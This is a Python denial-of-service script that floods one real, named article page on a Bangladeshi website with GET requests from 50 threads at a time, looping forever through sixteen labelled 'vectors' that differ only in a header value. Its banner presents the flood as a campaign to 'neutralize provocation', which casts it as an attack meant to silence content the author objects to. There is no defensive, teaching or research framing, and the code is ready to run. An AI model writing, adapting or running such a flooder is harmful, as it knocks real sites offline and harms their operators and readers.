import threading
import requests
import time
import sys
import os

# --- MISSION CONFIGURATION ---
TARGET = "https://ikhlasbd.com/article_details/8200"
# All 16 Professional Vectors Included
VECTORS = [
    "FLOOD", "GLORY", "CIBI", "QUANTUM", "PIDORAS", "BYPASS", 
    "THUNDER", "DESTROY", "FLOODVIP", "MIXBIL", "H2-FUMI", 
    "H2-DEVIL", "H2-BYPASS", "H2-FLOOD", "HTTPCOSTUM", "ULTRA"
]

sent_count = 0
stop_vector = False

def request_engine(vector_name):
    global sent_count, stop_vector
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'X-Request-Vector': vector_name,
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
    }
    
    while not stop_vector:
        try:
            # Direct impact on the provocative content
            response = requests.get(TARGET, headers=headers, timeout=10)
            sent_count += 1
            sys.stdout.write(f"\r\033[1;32m[+] MISSION: ACTIVE | VECTOR: {vector_name} | SENT: {sent_count} | STATUS: {response.status_code}\033[0m")
            sys.stdout.flush()
        except:
            # Auto-retry on connection failure
            continue

def run_mission():
    global sent_count, stop_vector
    os.system('clear')
    print("\033[1;34m" + "="*65)
    print("      ULTIMATE GUARDIAN v31.1 - 24/7 PERSISTENCE ACTIVE          ")
    print("      OBJECTIVE: NEUTRALIZE PROVOCATION | PROTECT LIVES          ")
    print("="*65 + "\033[0m")
    
    while True: # Infinite 24/7 Loop
        for vector in VECTORS:
            print(f"\n\033[1;33m[*] INITIATING VECTOR: {vector} ...\033[0m")
            sent_count = 0
            stop_vector = False
            
            # Optimized thread pool for mobile stability
            threads = []
            for i in range(50):
                t = threading.Thread(target=request_engine, args=(vector,))
                t.daemon = True
                t.start()
                threads.append(t)

            # Each vector runs for 60 seconds then rotates
            time.sleep(60) 
            stop_vector = True
            print(f"\n\033[1;36m[#] Phase {vector} Completed. Rotating...\033[0m")
            time.sleep(2)

if __name__ == "__main__":
    try:
        run_mission()
    except KeyboardInterrupt:
        sys.exit()
